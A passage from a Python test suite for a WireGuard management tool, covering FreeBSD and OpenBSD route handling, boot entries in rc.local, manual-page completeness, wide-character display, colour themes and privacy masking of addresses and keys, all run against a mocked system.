rc, out, err = fwg("peer", "add", "wg0", "site", "--public-key", RP[1], "--allowed-ips", "10.60.0.2/32,192.168.70.0/24")
fb_calls = sysm.take()
check("FreeBSD, peer add: a network behind the peer gets its route by route(8), into the tunnel",
      (0, True, False),
      (rc, "route -q -n add -inet 192.168.70.0/24 -interface wg0" in fb_calls, any(x.startswith("ip ") for x in fb_calls)))
rc, out, err = fwg("peer", "set", "wg0", "site", "--allowed-ips", "10.60.0.2/32,fd70::/64")
fb_calls = sysm.take()
check("FreeBSD, peer set: the old network's route is taken away and the new one's, here IPv6, added",
      (True, True), ("route -q -n delete -inet 192.168.70.0/24 -interface wg0" in fb_calls,
                     "route -q -n add -inet6 fd70::/64 -interface wg0" in fb_calls))
sysm.netstat = ("Routing tables\n\nInternet:\nDestination        Gateway            Flags     Netif Expire\n"
                "default            203.0.113.1        UGS      vtnet0\n"
                "10.60.0.0/24       link#3             U           wg0\n"
                "192.168.80.0/24    link#1             U        vtnet0\n"
                "192.168.81.0/24    link#3             U           wg0\n"
                "192.168.82.9       link#1             UH       vtnet0\n")
net = ipaddress.ip_network
check("FreeBSD: who already has a route to a network is read from netstat: another interface is in the way, "
      "the tunnel itself is not, a network nobody has is free; one address is found without its /32",
      ("vtnet0", None, None, "vtnet0", "vtnet0"),
      (wt.route_owner(net("192.168.80.0/24"), "wg0"), wt.route_owner(net("192.168.81.0/24"), "wg0"),
       wt.route_owner(net("192.168.83.0/24"), "wg0"), wt.route_owner(net("192.168.82.9/32"), "wg0"),
       wt.route_owner(net("0.0.0.0/0"), "wg0")))
rc, out, err = fwg("peer", "add", "wg0", "lan", "--public-key", RP[2], "--allowed-ips", "192.168.80.0/24")
fb_calls = sysm.take()
rc2, out2, err2 = fwg("check", "wg0")
check("FreeBSD: a network another interface already has a route to is left to it and said, by the change and "
      "by check", (0, False, True, True),
      (rc, any("192.168.80.0/24" in x for x in fb_calls), "192.168.80.0/24 already has a route by vtnet0" in out,
       "192.168.80.0/24, an AllowedIP of lan, already has a route by vtnet0" in out2))
sysm.netstat = ""

# what is not done yet is refused in words, fb_before anything is written
fb_before = read(os.path.join(FB, "wg0.conf"))
rc, out, err = fwg("peer", "set", "wg0", "site", "--limit", "10M")
rc2, out2, err2 = fwg("peer", "set", "wg0", "site", "--quota", "50G")
rc3, out3, err3 = fwg("peer", "set", "wg0", "site", "--quota", "50G", "--over", "suspend")
check("FreeBSD: a rate limit, and a quota that would hold to a rate, are refused in words and nothing is "
      "written; a quota that suspends is taken",
      (1, True, 1, True, 0, "50G/month", "suspend"),
      (rc, "not done on FreeBSD yet" in err, rc2, "--over suspend" in err2, rc3,
       fconf().find_peer("site").cget("Quota"), fconf().find_peer("site").cget("Over")))
rc, out, err = fwg("add", "wgn", "--address", "10.63.0.1/24", "--nat")
rc2, out2, err2 = fwg("set", "wg0", "--nat", "on")
check("FreeBSD: --nat is refused in words, at add and at set, and no tunnel is made for it",
      (1, True, False, 1), (rc, "--nat is not done on FreeBSD yet" in err,
                            os.path.exists(os.path.join(FB, "wgn.conf")), rc2))

# a file brought from Linux: a quota that says "a rate", and a limit
fb_conf = fconf()
fb_conf.find_peer("site").cset("Over", "2M")
fb_conf.find_peer("lan").cset("Limit", "10M/5M")
write(os.path.join(FB, "wg0.conf"), fb_conf.text())
sysm.dump = "\t".join(["wg0", "x", RP[0], "51820", "off"]) + "\n" + "\n".join(
    "\t".join(["wg0", RP[i], "(none)", "198.51.100.7:4000", "10.60.0.%d/32" % i, str(int(time.time()) - 5),
               str(60 * 2 ** 30), "0", "off"]) for i in (1, 2)) + "\n"
write(os.path.join(FB, ".wgtraf-usage.json"), json.dumps(
    {"wg0/" + RP[1]: {"used": 60 * 2 ** 30, "all": 60 * 2 ** 30, "period": MONTH, "warned": 95, "rx": 60 * 2 ** 30, "tx": 0}}))
sysm.take()

# check and doctor
sysm.sysctl = {"net.inet.ip.forwarding": "0", "net.inet6.ip6.forwarding": "1"}
rc, out, err = fwg("check", "wg0")
check("FreeBSD, check: forwarding is read from sysctl", (True, False),
      ("IPv4 forwarding is off" in out, "IPv6 forwarding is off" in out))
sysm.sysctl = {"net.inet.ip.forwarding": "1"}
sysm.pf = "Status: Enabled for 3 days 02:11:07           Debug: Urgent\n"
sysm.route_dev = "vtnet0"
keep_ping = wt.ping
wt.ping = lambda host, *a, **k: []
rc, out, err = fwg("doctor", "wg0")
rc2, out2, err2 = fwg("doctor", "wg0", "site")
wt.ping = keep_ping
check("FreeBSD, doctor: pf is spoken of where ufw would be, nothing is asked of timedatectl, and where a "
      "peer's packets leave is read from route(8)",
      (True, False, False, True),
      ("pf is on, and wgtraf does not read its rules" in out, "ufw" in out, "clock" in out,
       "leave by vtnet0, not wg0" in out2))
sysm.route_dev, sysm.pf, sysm.sysctl = "wg0", "", {}


rc, out, err = fwg("due")
fb_calls = sysm.take()
site = fconf().find_peer("site")
check("FreeBSD: a peer over a quota whose file says to hold it to a rate is suspended instead, and told why: "
      "a quota nothing enforces would be none",
      (True, "quota", True, False),
      (site.suspended, site.cget("Held"), "cannot be held to a rate on FreeBSD yet" in out,
       any(x.startswith("tc ") for x in fb_calls)))
rc, out, err = fwg("apply", "wg0")
check("FreeBSD: a rate in a file is said not to be in place, and no tc is asked for", (0, True, False),
      (rc, "not put in place on FreeBSD yet" in out, any(x.startswith("tc ") for x in sysm.take())))
rc, out, err = fwg("limits", "wg0", "--show")
check("FreeBSD, limits --show: says so too", (0, True), (rc, "no rate limits are put in place on FreeBSD yet" in out))

wt.OS, wt.DEFAULT_DIR = linux_os, linux_dir
sysm.up, sysm.running, sysm.fail, sysm.dump, sysm.routes = linux_state
sysm.rc = {}
sysm.take()
check("the kernel's receive time is asked for by the number this system gives it", True,
      wt.SO_TIMESTAMP == getattr(socket, "SO_TIMESTAMP", 0x800 if sys.platform.startswith("openbsd") else
                                 0x400 if "bsd" in sys.platform else 29))

# ------------------------------------------------------------- OpenBSD

OB = os.path.join(TMP, "openbsd")
os.mkdir(OB)
wt.OS = wt.OpenBSD()
wt.OS.RC_LOCAL = os.path.join(TMP, "rc.local")
wt.DEFAULT_DIR = OB
linux_state = (set(sysm.up), dict(sysm.running), sysm.fail, sysm.dump, dict(sysm.routes), sysm.route_dev)
sysm.up, sysm.running, sysm.fail, sysm.dump, sysm.routes = set(), {}, None, "", {}
sysm.take()
WGIF = ("lo0: flags=2008049<UP,LOOPBACK,RUNNING,MULTICAST,LRO> mtu 32768\n\tinet 127.0.0.1 netmask 0xff000000\n"
        "vio0: flags=8843<UP,BROADCAST,RUNNING,SIMPLEX,MULTICAST> mtu 1500\n\tdescription: wg-quick: sham\n"
        "\tinet 192.0.2.10 netmask 0xffffff00 broadcast 192.0.2.255\n"
        "wg0: flags=80c3<UP,BROADCAST,RUNNING,NOARP,MULTICAST> mtu 1420\n\tdescription: wg-quick: office\n"
        "\tindex 5 priority 0 llprio 3\n\twgport 51820\n\tgroups: wg\n"
        "\tinet6 fe80::1%wg0 prefixlen 64 scopeid 0x5\n"
        "\tinet 10.60.0.1 netmask 0xffffff00 broadcast 10.60.0.255\n\tinet6 fd60::1 prefixlen 64\n"
        "wg1: flags=80c3<UP,BROADCAST,RUNNING,NOARP,MULTICAST> mtu 1420\n\tdescription: wg-quick: wg0\n"
        "\tinet 10.61.0.1 netmask 0xffffff00 broadcast 10.61.0.255\n"
        "wg2: flags=80c3<UP,BROADCAST,RUNNING,NOARP,MULTICAST> mtu 1420\n\tgroups: wg\n")


def owg(*argv):
    return wg(*(argv + ("--dir", OB)))


def oconf(name="office"):
    return wt.Conf.parse(read(os.path.join(OB, name + ".conf")))


def route_says(dest, mask, dev, prio):
    return ("   route to: %s\ndestination: %s\n%s  interface: %s\n if address: 192.0.2.1\n   priority: %s\n"
            "      flags: <UP,DONE>\n" % (dest, dest, "       mask: %s\n" % mask if mask else "", dev, prio))


check("OpenBSD: the files are in /etc/wireguard, a tunnel starts at boot by a line in rc.local, and it says "
      "what it does not do yet", ("/etc/wireguard", "a line in /etc/rc.local", False, False, "OpenBSD"),
      (wt.OpenBSD.conf_dir, wt.OpenBSD.boot_by, wt.OS.can_shape, wt.OS.can_nat, wt.OS.name))
sysm.ifconfig = WGIF
sysm.up = {"wg0", "wg1", "wg2"}
check("OpenBSD: a tunnel runs on the first free wgN and is known by that interface's description, as wg-quick "
      "knows it; one made by hand is its own name; a description on another kind of interface is nobody's",
      ("wg0", "wg1", "wg2", "nosuch", ["office", "wg0", "wg2"], ["office", "wg0", "wg2"]),
      (wt.OS.real("office"), wt.OS.real("wg0"), wt.OS.real("wg2"), wt.OS.real("nosuch"),
       wt.OS.named(["wg0", "wg1", "wg2"]), wt.up_ifaces()))
sysm.dump = ("wg0\tx\t%s\t51820\toff\nwg0\t%s\t(none)\t198.51.100.7:4000\t10.60.0.2/32\t%d\t10\t20\toff\n"
             "wg1\tx\t%s\t51821\toff\n" % (RP[0], RP[1], int(time.time()) - 5, RP[2]))
seen = wt.parse_dump(wt.live_dump())
check("OpenBSD: what wg shows is read under the tunnels' names, not the kernel's",
      (["office", "wg0"], 51820, 51821, 1), (sorted(seen), seen["office"]["port"], seen["wg0"]["port"],
                                             len(seen["office"]["peers"])))
sysm.up, sysm.dump, sysm.ifconfig = set(), "", ""
rc, out, err = owg("add", "office", "--address", "10.60.0.1/24,fd60::1/64", "--endpoint", "vpn.example.com", "--boot")
rc2, out2, err2 = owg("add", "wg0", "--address", "10.61.0.1/24", "--boot")
lines = read(wt.OS.RC_LOCAL).split("\n")
check("OpenBSD, add --boot: each tunnel gets a line of wgtraf's own in rc.local, by wg-quick's full path",
      (0, 0, ["/usr/local/bin/wg-quick up office  # wgtraf", "/usr/local/bin/wg-quick up wg0  # wgtraf", ""], True),
      (rc, rc2, lines, "yes" in owg("list")[1]))
write(wt.OS.RC_LOCAL, "# mine\nntpd -s\n" + read(wt.OS.RC_LOCAL))
rc, out, err = owg("disable", "office")
rc2, out2, err2 = owg("disable", "office")
check("OpenBSD, disable: that tunnel's line alone goes, what else is in rc.local stays, and twice is no harm",
      (0, 0, "# mine\nntpd -s\n/usr/local/bin/wg-quick up wg0  # wgtraf\n"), (rc, rc2, read(wt.OS.RC_LOCAL)))
rc, out, err = wg("enable", "office", "--dir", os.path.join(TMP, "elsewhere-ob"))
check("OpenBSD: starting at boot is only for the directory wg-quick reads, and it is named for what it is",
      (1, True), (rc, "a line in /etc/rc.local" in err or "no tunnel" in err))
sysm.ifconfig, sysm.up = WGIF, {"wg0", "wg1"}
sysm.running, sysm.route_get = {}, {"192.168.7.0/24": ""}
sysm.take()
rc, out, err = owg("peer", "add", "office", "site", "--public-key", RP[1], "--allowed-ips", "10.60.0.2/32,192.168.7.0/24")
calls = sysm.take()
check("OpenBSD, peer add: wg is asked by the kernel's name for the tunnel, and a network behind the peer gets "
      "its route as wg-quick gives it: by the tunnel's own address",
      (0, True, True, True),
      (rc, any(c.startswith("wg syncconf wg0 ") for c in calls), "office" not in " ".join(c for c in calls if c.startswith("wg ")),
       "route -q -n add -inet 192.168.7.0/24 -iface 10.60.0.1" in calls))
sysm.route_get = {"fd77::/64": "", "192.168.7.0/24": route_says("192.168.7.0", "255.255.255.0", "wg0", "8 (static)")}
rc, out, err = owg("peer", "set", "office", "site", "--allowed-ips", "10.60.0.2/32,fd77::/64")
calls = sysm.take()
check("OpenBSD, peer set: the old network's route is taken away, being the tunnel's own, and the new one's, "
      "here IPv6, added by the tunnel's IPv6 address and not its link-local one",
      (0, True, True),
      (rc, "route -q -n delete -inet 192.168.7.0/24" in calls, "route -q -n add -inet6 fd77::/64 -iface fd60::1" in calls))
sysm.route_get = {"fd77::/64": route_says("fd77::", "ffff:ffff:ffff:ffff::", "vio0", "8 (static)"), "10.9.0.0/16": ""}
rc, out, err = owg("peer", "set", "office", "site", "--allowed-ips", "10.60.0.2/32,10.9.0.0/16")
check("OpenBSD: a route that is no longer the tunnel's is not taken away with the peer's network",
      (0, False), (rc, any(" delete " in c for c in sysm.take())))
sysm.route_get = {
    "192.168.60.0/24": route_says("192.168.60.0", "255.255.255.0", "vio0", "8 (static)"),
    "192.168.61.0/24": route_says("192.168.61.0", "255.255.255.0", "vio0", "4 (connected)"),
    "192.168.62.0/24": route_says("192.168.62.0", "255.255.255.0", "wg0", "8 (static)"),
    "192.168.63.0/24": route_says("default", "", "vio0", "8 (static)"),
    "192.168.64.0/24": route_says("192.168.0.0", "255.255.0.0", "vio0", "8 (static)"),
    "192.168.65.0/24": route_says("192.168.65.0", "255.255.255.0", "wg1", "8 (static)")}
nets = [ipaddress.ip_network("192.168.%d.0/24" % i) for i in range(60, 66)]
check("OpenBSD: who has a route to exactly a network is asked of route(8): another interface is in the way, "
      "the tunnel's own is not, nor is a default route or a wider one that merely covers it; another tunnel "
      "is named by its name",
      ["vio0", "vio0", None, None, None, "wg0"], [wt.OS.route_owner(n, "office") for n in nets])
check("OpenBSD: what such a route means goes by its priority: at the tunnel's own the tunnel will not start, "
      "at a better one it starts and the other route is the one used",
      (True, True), ("wg-quick will not bring office up" in wt.OS.route_clash(nets[0], "office"),
                     "office comes up all the same" in wt.OS.route_clash(nets[1], "office")))
rc, out, err = owg("peer", "add", "office", "lan", "--public-key", RP[3], "--allowed-ips", "192.168.61.0/24")
calls = sysm.take()
rc2, out2, err2 = owg("check", "office")
check("OpenBSD: a network another interface already has a route to is left to it and said, by the change and "
      "by check, in this system's words",
      (0, False, True, True),
      (rc, any("192.168.61.0/24" in c and " add " in c for c in calls),
       "192.168.61.0/24 already has a route by vio0" in out and "comes up all the same" in out,
       "192.168.61.0/24, an AllowedIP of lan, already has a route by vio0. office comes up all the same" in out2))
sysm.route_get = {}
rc, out, err = owg("peer", "set", "office", "site", "--limit", "5M")
rc2, out2, err2 = owg("set", "office", "--nat", "on")
check("OpenBSD: a rate limit and --nat are refused in words that say what will do them here",
      (1, True, 1, True), (rc, "not done on OpenBSD yet" in err and "pf's queues" in err, rc2,
                           "--nat is not done on OpenBSD yet" in err2))
sysm.sysctl = {"net.inet.ip.forwarding": "0", "net.inet6.ip6.forwarding": "1"}
sysm.route_dev = "wg1"
check("OpenBSD: forwarding is read from sysctl, and where packets for an address go is said by the tunnel's name",
      (False, True, "wg0"), (wt.OS.forwarding(4), wt.OS.forwarding(6), wt.OS.route_dev("10.61.0.9")))
check("the message that carries a packet's receive time has its own number on each system", True,
      wt.SCM_TIMESTAMP == getattr(socket, "SCM_TIMESTAMP", 4 if sys.platform.startswith("openbsd") else
                                  2 if "bsd" in sys.platform else wt.SO_TIMESTAMP))
wt.OS, wt.DEFAULT_DIR = linux_os, linux_dir
sysm.up, sysm.running, sysm.fail, sysm.dump, sysm.routes, sysm.route_dev = linux_state
sysm.ifconfig, sysm.route_get, sysm.sysctl = "", {}, {}
sysm.take()

# ------------------------------------------------- the manual page

MAN = os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "docs", "wgtraf.1")
if os.path.exists(MAN):
    page = read(MAN).replace("\\-", "-")
    takes = {}


    def options_of(parser, name=""):
        for act in parser._actions:
            if isinstance(act, argparse._SubParsersAction):
                for sub_name, sub_parser in act.choices.items():
                    options_of(sub_parser, (name + " " + sub_name).strip())
            elif act.help != argparse.SUPPRESS:
                for o in act.option_strings:
                    takes.setdefault(o, name or "wgtraf")
                for word in (act.choices or ()) if act.option_strings else ():
                    takes.setdefault("%s %s" % (act.option_strings[-1], word), name)


    options_of(wt.build_parser())
    absent = sorted(o for o in takes if " " not in o and not re.search(r"(?<![\w-])%s(?![\w-])" % re.escape(o), page))
    unsaid = sorted(o for o in takes if " " in o and not re.search(r"(?<![\w-])%s(?![\w-])" % re.escape(o.split()[1]), page))
    check("the manual page names every option every command takes, short and long, and every value one is "
          "chosen from", ([], [], True), (absent, unsaid, len(takes) > 90))
    check("and every event, every variable of the environment wgtraf reads or sets, every note it keeps in a "
          "file, and every exit status",
          ([], [], [], []),
          ([k for k in wt.EVENT_KINDS if not re.search(r"(?<![\w-])%s(?![\w-])" % re.escape(k), page)],
           [v for v in ("WGTRAF_DIR", "WGTRAF_DEBUG", "XDG_CONFIG_HOME", "WGTRAF_EVENT", "WGTRAF_TUNNEL",
                        "WGTRAF_PEER", "WGTRAF_KEY", "WGTRAF_TEXT", "WGTRAF_TIME") if v not in page],
           [n for n in ("Name", "Endpoint", "ClientDNS", "Suspended", "Resume", "Expires", "Quota", "Over",
                        "Limit", "Held") if '"# %s ="' % n not in page],
           [n for n in ("0", "1", "2", "130") if "\n.B %s\n" % n not in page]))
    check("the manual page is of this version and its day", True,
          page.startswith('.TH WGTRAF 1 "%s" "wgtraf %s"' % (wt.RELEASED, wt.VERSION)))
else:
    print("skip  the manual page: not beside the tests here")

# ------------------------------------------------- names beyond ASCII

YAMADA = "\u5c71\u7530\u30ce\u30fc\u30c8"          # a name in Japanese: five characters, ten columns
check("width: wide characters take two columns, combining marks none",
      (10, 5, 1, 3), (wt.wlen(YAMADA), len(YAMADA), wt.wlen("e\u0301"), wt.wlen("abc")))
check("width: cut and padded by columns, not by characters",
      (YAMADA[:2], YAMADA[:2] + " ", "  " + YAMADA[:1], YAMADA[:3] + "~", YAMADA + "  "),
      (wt.clip(YAMADA, 5), wt.fit(YAMADA, 5), wt.fit(YAMADA[:1], 4, True), wt.cell(YAMADA, 7), wt.cell(YAMADA, 12)))
rc, out, err = wg("peer", "add", "wg0", YAMADA)
check("peer add: a name in Japanese is a name", (0, YAMADA), (rc, wt.Conf.parse(read(path)).find_peer(YAMADA).name))
rc, out, err = wg("peer", "list", "wg0")
starts = set()
for x in out.splitlines():
    m = re.match(r"^(.*?\S)(\s{2,})\S", x)
    starts.add(wt.wlen(m.group(1)) + len(m.group(2)))
check("peer list: the second column starts at the same place on every line, beside it or not",
      (1, True), (len(starts), any(x.startswith(YAMADA) for x in out.splitlines())))
named = cache.load()["wg0"].copy()
named.find_peer("alice").cset("Name", YAMADA)
monj = wt.Monitor()
for i, f in enumerate(F):
    monj.update(wt.parse_dump(f), {"wg0": named}, T0 + i)
lines = []
for head, rows in (wt.peer_table(monj.peers(), T0 + 2, 78), wt.user_table(monj.peers("session"), 78)):
    lines += [head] + [r for r, _ in rows]
lines += [r for r, _ in wt.event_lines(monj.events, 78)] + wt.detail_lines(monj.tunnels["wg0"].peers[PA], T0 + 2, 78, 20)
check("screens: with such a name every line is still exactly as wide as the screen",
      ({78}, True), ({wt.wlen(x) for x in lines}, any(YAMADA in x for x in lines)))
check("names: cleaning takes out control characters, not Japanese", YAMADA, wt.clean(YAMADA + "\x1b"))
wg("peer", "remove", "wg0", YAMADA)

# -------------------------------------------------------- themes, options

COLOURS = {"black", "red", "green", "yellow", "blue", "magenta", "cyan", "white"}
check("themes: five of them, each saying how every part of the screen looks, in colours curses has",
      (["blue", "dark", "light", "green", "mono"], True, True),
      (list(wt.THEMES), all(sorted(roles) == sorted(wt.THEME_ROLES) for _, roles in wt.THEMES.values()),
       all(((fg is None and bg is None) or (fg.partition("/")[0] in COLOURS and bg.partition("/")[0] in COLOURS
                                             and (fg.partition("/")[2] or "16").isdigit()
                                             and (bg.partition("/")[2] or "red") in COLOURS)) and set(how) <= set("bru")
           for _, roles in wt.THEMES.values() for fg, bg, how in roles.values())))
check("themes: within one, what is up, what is down and what is a warning never look the same",
      True, all(len({roles[r] for r in ("ok", "err", "warn")}) == 3 for name, (_, roles) in wt.THEMES.items()
                if name != "mono") and len({wt.THEMES["mono"][1][r] for r in ("body", "err", "warn")}) == 3)
check("themes: bold black, which terminals draw grey, is never asked for: colour 16 where there are 256 "
      "colours, no bold where there are 8",
      (False, ("black", "cyan", ""), (16, "cyan", "b"), False),
      (any(fg == "black" and "b" in how for name in wt.THEMES for fg, bg, how in wt.theme_plan(name, False).values()),
       wt.theme_plan("blue", False)["sel"], wt.theme_plan("blue", True)["sel"],
       any(fg == "black" for name in wt.THEMES for fg, bg, how in wt.theme_plan(name, True).values())))
check("themes: a colour of the 256 is used where the terminal has them, and its plain name where not",
      ((28, "white", ""), ("green", "white", ""), (None, None, "bu")),
      (wt.theme_plan("light", True)["ok"], wt.theme_plan("light", False)["ok"], wt.theme_plan("mono", True)["err"]))
check("themes: blue with eight colours shows trouble as white on red, since red on blue cannot be read; with 256 "
      "it is a red that can", (("white", "red", "b"), (203, "blue", "b")),
      (wt.theme_plan("blue", False)["err"], wt.theme_plan("blue", True)["err"]))
check("themes: in the two without colours to tell by, a row that is down is not drawn like the row under the cursor",
      [True, True], [wt.THEMES[n][1]["err"][2] != wt.THEMES[n][1]["sel"][2] and "r" not in wt.THEMES[n][1]["err"][2]
                     for n in ("green", "mono")])
check("options: every choice's line fits beside it on the narrowest screen", [],
      [(key, ch) for key, title, choices, about in wt.OPTIONS for ch in choices
       if len("%-10s < %s >   %s" % (title, ch, about[ch])) > 70])
os.environ["XDG_CONFIG_HOME"] = os.path.join(TMP, "config")
FIRST = {"theme": "blue", "rates": "bits", "privacy": "off", "bell": "off"}
check("options: with nothing saved, the first choice of each", FIRST, wt.load_options())
wt.save_options(dict(FIRST, theme="green", bell="flash"))
check("options: what is chosen is remembered, in a file of the user's own",
      (dict(FIRST, theme="green", bell="flash"), True),
      (wt.load_options(), wt.options_path().startswith(os.path.join(TMP, "config", "wgtraf"))))
write(wt.options_path(), '{"theme": "pink", "rates": "bytes", "bell": 7, "other": 1}')
check("options: a saved value that is not one of the choices is not taken, the others are",
      dict(FIRST, rates="bytes"), wt.load_options())
write(wt.options_path(), "not json")
check("options: nor is a file that cannot be read", FIRST, wt.load_options())
os.unlink(wt.options_path())

shown_m = wt.Monitor()
for i, f in enumerate(F):
    shown_m.update(wt.parse_dump(f), cache.load(), T0 + i)
alice_s = shown_m.tunnels["wg0"].peers[PA]
alice_s.rx_rate = 125000.0


def screens_of(m):
    lines = []
    for head, rows in (wt.tunnel_table(m.tunnel_list(), 98), wt.peer_table(m.peers(), T0 + 2, 98),
                       wt.user_table(m.peers("session"), 98), wt.flow_table(m.tunnel_list(), 98)):
        lines += [head] + [r for r, _ in rows]
    return lines + wt.flow_lines(m, 98, 6) + [r for r, _ in wt.event_lines(m.events, 98)] + wt.detail_lines(alice_s, T0 + 2, 98, 20)


plain = screens_of(shown_m)
wt.SHOW["rates"] = "bytes"
bytes_now = screens_of(shown_m)
check("rates: in bytes a second where the options say so, in every table and with the heading to match",
      (["125.0 kB/s", "125.0k", "999 B/s", "1.0 kB/s"], True, True, True, {98}),
      ([wt.fmt_rate(125000), wt.fmt_rate_short(125000), wt.fmt_rate(999), wt.fmt_rate(1000)],
       any("Rx B/s" in x for x in bytes_now) and not any("Rx b/s" in x for x in bytes_now),
       any("Rx b/s" in x for x in plain) and not any("B/s" in x for x in plain),
       any("125.0 kB/s" in x for x in bytes_now) and any("1.0 Mb/s" in x for x in plain),
       {len(x) for x in bytes_now}))
wt.SHOW["rates"] = "bits"
check("rates: and in bits a second otherwise", ["1.0 Mb/s", "1.0M"], [wt.fmt_rate(125000), wt.fmt_rate_short(125000)])
wt.SHOW["private"] = True
hidden_now = "\n".join(screens_of(shown_m))
as_json = json.dumps(shown_m.as_dict())
wt.SHOW["private"] = False
seen_now = "\n".join(plain)
check("privacy: endpoints, addresses and keys are on the screens as they are, by default",
      [True] * 4, [x in seen_now for x in ("198.51.100.99:41000", "10.8.0.2/32", PA, E[:10])])
check("privacy: and on none of them in privacy mode, nor in what an event says, nor in JSON; names stay",
      ([False] * 6, True, True, False, {98}),
      ([x in hidden_now for x in ("198.51.100", "203.0.113", "10.8.0.", PA, PB[:10], E[:10])],
       "(hidden)" in hidden_now and "(unnamed)" in hidden_now, "alice" in hidden_now and "bob" in hidden_now,
       "198.51.100" in as_json or PA in as_json, {len(x) for x in hidden_now.split("\n")}))
check("privacy: addresses of both families are found in a line of text, and nothing else is touched",
      ["(hidden) -> (hidden)", "handshake from (hidden)", "no handshake for 3m 20s", "has used 83% of its quota (850 MiB of 1.00 GiB)"],
      [(wt.SHOW.update(private=True), wt.hide_addresses(x), wt.SHOW.update(private=False))[1]
       for x in ("198.51.100.7:40000 -> [2001:db8::7]:41000", "handshake from 2001:db8:1::5",
                 "no handshake for 3m 20s", "has used 83% of its quota (850 MiB of 1.00 GiB)")])
wt.SHOW["private"] = True


class Unnamed:
    name, key = "", E


check("privacy: a key is hidden in a line of text, a peer called by the start of its key is not named by "
      "it, and a time of day is left alone",
      ["Removed (unnamed) from wg0", "public key: (hidden)", "suspended until 2027-01-31 18:00:05", "(hidden) at 10:14:50"],
      [wt.hide_addresses(x, [Unnamed]) for x in ("Removed %s from wg0" % E[:10], "public key: %s" % PA,
                                                 "suspended until 2027-01-31 18:00:05", "2001:db8::7 at 10:14:50")])
wt.SHOW.update(private=False, rates="bytes")
limited = copy.copy(alice_s)
limited.limit = "16M/4M"
check("rates: a peer's rate limit is shown in bytes too, where rates are", (True, True),
      (any("2.0 MB/s to it, 500.0 kB/s from it" in x for x in wt.detail_lines(limited, T0 + 2, 98, 20)),
       (wt.SHOW.update(rates="bits"), any("16Mbit/s to it, 4Mbit/s from it" in x
                                          for x in wt.detail_lines(limited, T0 + 2, 98, 20)))[1]))
bell_m = wt.Monitor()
for i, d in enumerate((F[0], F[1], "", F[1])):
    bell_m.update(wt.parse_dump(d), cache.load(), T0 + i)
check("bell: a tunnel going down is trouble; a rekey, a roam and a tunnel coming up are not", (1, True),
      (bell_m.trouble, sum(bell_m.counts.values()) > 1))
sysm.dump = F[2]
rc, out, err = wg("status", "--dir", M, "--seconds", "0", "--private", "--rates", "bytes")
rc2, out2, err2 = wg("status", "--dir", M, "--seconds", "0")
sysm.dump = ""
check("status --private --rates bytes: the same on the command line, for that run only",
      (0, True, False, True, True, True),
      (rc, "(hidden)" in out and "Rx B/s" in out, "198.51.100" in out, "alice" in out,
       "198.51.100.99:41000" in out2 and "Rx b/s" in out2, wt.SHOW == {"rates": "bits", "private": False}))

# ---------------------------------------------------------- screens, as text

mon = wt.Monitor()
for i, f in enumerate(F):
    mon.update(wt.parse_dump(f), cache.load(), T0 + i)
now = T0 + 2
for width in (70, 78, 118, 158):
    lines = []
    for head, rows in (wt.tunnel_table(mon.tunnel_list(), width), wt.peer_table(mon.peers(), now, width),
                       wt.user_table(mon.peers("session"), width), wt.flow_table(mon.tunnel_list(), width)):
        lines += [head] + [r for r, _ in rows]
    lines += wt.flow_lines(mon, width, 6) + [r for r, _ in wt.event_lines(mon.events, width)]
    lines += wt.detail_lines(mon.tunnels["wg0"].peers[PA], now, width, 20)
    check("screens: every line is exactly %d wide" % width, {width}, {len(x) for x in lines})
head, rows = wt.peer_table(mon.peers(), now, 78)
check("screens: the peer table at 80 columns",
      ["Tunnel", "Peer", "Endpoint", "Handshk", "Rx", "b/s", "Tx", "b/s", "State"], head.split())
check("screens: a peer's row, coloured by its state",
      (["wg0", "alice", "198.51.100.99:41000", "0s", "0", "0", "up"], "ok"),
      [(r.split(), tag) for r, tag in rows if " alice " in r][0])
check("screens: wider terminals get more columns", (False, True, True),
      ("Allowed IPs" in head, "Allowed IPs" in wt.peer_table(mon.peers(), now, 98)[0],
       "Rx total" in wt.peer_table(mon.peers(), now, 118)[0]))
head, rows = wt.user_table(mon.peers("session"), 78)
check("screens: top users, ranked, with their share of the session's traffic",
      ["1", "alice", "wg0", "0", "0", "366", "KiB", "100%", "up", "369", "KiB"], rows[0][0].split())
head, rows = wt.tunnel_table(mon.tunnel_list(), 78)
check("screens: a tunnel's row counts the peers that are up", ["wg0", "up", "51820", "2/4"],
      rows[0][0].split()[:4])
check("screens: a suspended tunnel", (["wg1", "suspended", "-", "0/1"], "warn"),
      (rows[1][0].split()[:4], rows[1][1]))
flow = wt.flow_lines(mon, 78, 6)
check("screens: overall flow, figures on the left, history on the right",
      (True, True, True), (flow[2].startswith("Rx peak") and "1.0 Mb/s" in flow[2],
                           "Rx history, full scale 1.0 Mb/s" in flow[0], "#" in flow[1]))
ok, said = wt.capture(wt.suspend, M, "wg9", None)
check("display: a failed action comes back as one line", (False, True), (ok, said[-1].startswith("no tunnel wg9")))
check("display: the key help fits the narrowest screen",
      [" q quit  ? keys  t traffic  Tab tunnels  d detail  x suspend  a add",
       " q quit  ? keys  m monitor  x suspend user  X suspend tunnel  e change"],
      [wt.key_help(page, 71) for page in ("monitor", "traffic")])
ok, said = wt.run_command(D, ["peer", "set", "wg0", "alice", "--name", "alice"])
ok2, said2 = wt.run_command(D, ["peer", "set", "wg0"])
ok3, said3 = wt.run_command(D, ["peer", "set", "wg0", "nobody", "--name", "x"])
check("display: its changes are wgtraf commands run in place; errors come back as a line",
      ((True, ["alice: nothing to change"]), False, (False, True)),
      ((ok, said), ok2, (ok3, said3[-1].startswith("no peer 'nobody'"))))
frames = wt.parse_replay("@ 100\na\nb\n@ 101.5\nc\n")
check("replay: frames under their times", [(100.0, "a\nb"), (101.5, "c")], frames)

# ------------------------------------------------- the display itself (POSIX)

try:
    import curses
    # What the terminal the display is drawn on can do, as this machine's database has it.
    curses.setupterm("xterm-256color", os.open(os.devnull, os.O_WRONLY))
    CAPS = {cap: curses.tigetstr(cap) is not None for cap in ("flash", "rmcup")}
    import pty
    have_screen = os.name == "posix"
except ImportError:
    have_screen = False

if have_screen:
    import fcntl
    import select
    import termios

    RAW = [b""]

    RCODE = [None]

    def screen(extra, cols=80, lines=24, live=False, replay=None, env_more=None, feed=None, sig=None):
        """The display's screen as text. live: not a replay, but the stand-in system below. What it
        wrote to the terminal on the way is left in RAW[0], its exit status in RCODE[0].
        feed: [(seconds from the start, bytes)] typed at it as a person would, through the terminal.
        sig: (seconds from the start, a signal) sent to it."""
        master, slave = pty.openpty()
